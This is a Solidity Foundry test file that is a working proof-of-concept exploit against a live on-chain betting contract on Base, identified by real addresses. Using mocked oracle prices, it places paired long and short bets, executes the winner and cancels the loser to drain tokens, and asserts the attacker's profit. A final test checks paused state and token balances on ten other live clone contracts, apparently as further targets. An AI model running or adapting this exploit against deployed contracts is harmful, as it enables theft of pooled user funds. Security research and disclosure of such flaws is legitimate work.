// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function warp(uint256) external;
    function prank(address) external;
    function store(address, bytes32, bytes32) external;
    function deal(address, uint256) external;
    function mockCall(address, bytes calldata, bytes calldata) external;
}

interface IPyth {
    struct Price { int64 price; uint64 conf; int32 expo; uint64 publishTime; }
    struct PriceFeed { bytes32 id; Price price; Price emaPrice; }
    function getUpdateFee(bytes[] calldata) external view returns (uint256);
    function parsePriceFeedUpdates(bytes[] calldata, bytes32[] calldata, uint64, uint64) external payable returns (PriceFeed[] memory);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
}
interface ICochilliGame {
    function placeBet(uint256, bytes8, uint256, bool) external returns (uint256);
    function executeBet(uint256, bytes calldata, bytes calldata) external payable;
    function cancelBet(uint256) external;
    function lockedLiquidity() external view returns (uint256);
    function nextBetId() external view returns (uint256);
    function leverage() external view returns (uint16);
    function cancelBuffer() external view returns (uint24);
    function minBet() external view returns (uint256);
    function maxBet() external view returns (uint256);
    function maxUtilizedLiquidity() external view returns (uint256);
    function paused() external view returns (bool);
    function token() external view returns (address);
}

contract FreshCochilliTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant GAME = 0x119C8F1a2A05304ba5A2C0507D3192A539000F94;
    address constant OLD_TOSHI = 0x8544FE9D190fD7EC52860abBf45088E81Ee24a8c;
    address constant NEW_TOSHI = 0xAC1Bd2486aAf3B5C0fc3Fd868558b082a531B2B4;
    bytes8 constant PAIR = bytes8(0x4254435553440000);
    bytes32 constant BTCUSD_ID = 0xe62df6c8b4a85fe1a67db44dc12de5db330f7ac66b72dc658afedf0f4a415b43;
    address constant PYTH = 0x8250f4aF4B972684F7b336503E2D6dFeDeB1487a;
    uint256 constant PIN = 77062031;
    address constant ATTACKER = address(0xA11CE);
    bytes constant OPEN_VAA = hex"01";
    bytes constant CLOSE_VAA = hex"02";

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function setUp() public {
        vm.createSelectFork(vm.envString("BASE_RPC"), PIN);
        vm.store(OLD_TOSHI, keccak256(abi.encode(ATTACKER, uint256(0))), bytes32(uint256(10_000_000e18)));
        vm.deal(ATTACKER, 1 ether);
        vm.prank(ATTACKER);
        IERC20(OLD_TOSHI).approve(GAME, type(uint256).max);
    }

    function _mockPythOpenClose(int64 openP, int64 closeP, uint64 openTs, uint64 closeTs) internal {
        vm.mockCall(PYTH, abi.encodeWithSignature("getUpdateFee(bytes[])"), abi.encode(uint256(1)));
        bytes[] memory openData = new bytes[](1);
        openData[0] = OPEN_VAA;
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = BTCUSD_ID;
        IPyth.PriceFeed[] memory openRes = new IPyth.PriceFeed[](1);
        openRes[0] = IPyth.PriceFeed({id: BTCUSD_ID, price: IPyth.Price({price: openP, conf: 1, expo: -8, publishTime: openTs + 1}), emaPrice: IPyth.Price({price: openP, conf: 1, expo: -8, publishTime: openTs + 1})});
        vm.mockCall(PYTH, abi.encodeWithSelector(IPyth.parsePriceFeedUpdates.selector, openData, ids, openTs, openTs + 5), abi.encode(openRes));
        bytes[] memory closeData = new bytes[](1);
        closeData[0] = CLOSE_VAA;
        IPyth.PriceFeed[] memory closeRes = new IPyth.PriceFeed[](1);
        closeRes[0] = IPyth.PriceFeed({id: BTCUSD_ID, price: IPyth.Price({price: closeP, conf: 1, expo: -8, publishTime: closeTs + 1}), emaPrice: IPyth.Price({price: closeP, conf: 1, expo: -8, publishTime: closeTs + 1})});
        vm.mockCall(PYTH, abi.encodeWithSelector(IPyth.parsePriceFeedUpdates.selector, closeData, ids, closeTs, closeTs + 5), abi.encode(closeRes));
    }

    function _round(uint256 stake, bool executeBoth) internal returns (uint256 finalBal, uint256 gPlace, uint256 gExec, uint256 gCancel) {
        uint256 t0 = block.timestamp;
        uint256 g0 = gasleft();
        vm.prank(ATTACKER); uint256 longId = ICochilliGame(GAME).placeBet(stake, PAIR, 60, true);
        vm.prank(ATTACKER); uint256 shortId = ICochilliGame(GAME).placeBet(stake, PAIR, 60, false);
        gPlace = g0 - gasleft();
        _mockPythOpenClose(100, 90, uint64(t0), uint64(t0 + 60));
        vm.warp(t0 + 61);
        g0 = gasleft();
        vm.prank(ATTACKER); ICochilliGame(GAME).executeBet{value: 2}(shortId, OPEN_VAA, CLOSE_VAA);
        gExec = g0 - gasleft();
        if (executeBoth) {
            vm.prank(ATTACKER); ICochilliGame(GAME).executeBet{value: 2}(longId, OPEN_VAA, CLOSE_VAA);
        } else {
            vm.warp(t0 + 60 + uint256(ICochilliGame(GAME).cancelBuffer()) + 1);
            g0 = gasleft();
            vm.prank(ATTACKER); ICochilliGame(GAME).cancelBet(longId);
            gCancel = g0 - gasleft();
        }
        finalBal = IERC20(OLD_TOSHI).balanceOf(ATTACKER);
    }

    function test_fresh_max_round() public {
        uint256 c0 = IERC20(OLD_TOSHI).balanceOf(GAME);
        emit log_named_uint("pin", PIN);
        emit log_named_uint("block_timestamp", block.timestamp);
        emit log_named_uint("game_old_toshi_before", c0);
        emit log_named_uint("game_new_toshi", IERC20(NEW_TOSHI).balanceOf(GAME));
        emit log_named_uint("paused", ICochilliGame(GAME).paused() ? 1 : 0);
        emit log_named_uint("cancelBuffer", ICochilliGame(GAME).cancelBuffer());
        (uint256 bal, uint256 gP, uint256 gE, uint256 gC) = _round(5_000_000e18, false);
        emit log_named_uint("final_attacker_old_toshi", bal);
        emit log_named_uint("profit_toshi", bal - 10_000_000e18);
        emit log_named_uint("game_old_toshi_after", IERC20(OLD_TOSHI).balanceOf(GAME));
        emit log_named_uint("gas_place_two", gP);
        emit log_named_uint("gas_execute", gE);
        emit log_named_uint("gas_cancel", gC);
        require(bal == 13_500_000e18, "max profit mismatch");
        require(c0 - IERC20(OLD_TOSHI).balanceOf(GAME) == 3_500_000e18, "contract loss mismatch");
    }

    function test_fresh_min_round() public {
        (uint256 bal, uint256 gP, uint256 gE, uint256 gC) = _round(700_000e18, false);
        emit log_named_uint("min_final_attacker_old_toshi", bal);
        emit log_named_uint("min_profit_toshi", bal - 10_000_000e18);
        emit log_named_uint("min_gas_place_two", gP);
        emit log_named_uint("min_gas_execute", gE);
        emit log_named_uint("min_gas_cancel", gC);
        require(bal == 10_490_000e18, "min profit mismatch");
    }

    function test_fresh_control_both_loses() public {
        (uint256 bal,,,) = _round(5_000_000e18, true);
        emit log_named_uint("control_final_attacker_old_toshi", bal);
        require(bal == 8_500_000e18, "control should net 8.5M");
    }

    function test_clones_live() public {
        address[10] memory others = [
            0x0F95aeFE05Ef4df6ec98015B56b71648A8e563c1,
            0xb2Dd3df03717233967D61Df2316A37F24019C265,
            0xc765cEa5D10eE546FbBB60A90759c5Dc4CCe147e,
            0xcE42C112e617c9BB1Bd8238D6Bb83B89e112fDbc,
            0x3D0524a5D7961AA3BAa4E66b7ecA3FA26002e46D,
            0x8D5b64b8D8904E4aEc79F10468F347534D2A1b79,
            0xe46673A3d3b9e81D8F10A0908D274610D73B0720,
            0xEA6CEC09e9C8E9a0EA9335aa11719E39fB0C3a5E,
            0x4eceF1CDf620Af91949877960a7025722D98e9A7,
            0x9DbcD42F4c5881CCc87885aD05B060029C3FF6fB
        ];
        for (uint i;i<others.length;i++) {
            emit log_named_address("clone", others[i]);
            emit log_named_uint("  paused", ICochilliGame(others[i]).paused()?1:0);
            emit log_named_address("  token", ICochilliGame(others[i]).token());
            emit log_named_uint("  token_bal", IERC20(ICochilliGame(others[i]).token()).balanceOf(others[i]));
        }
    }
}
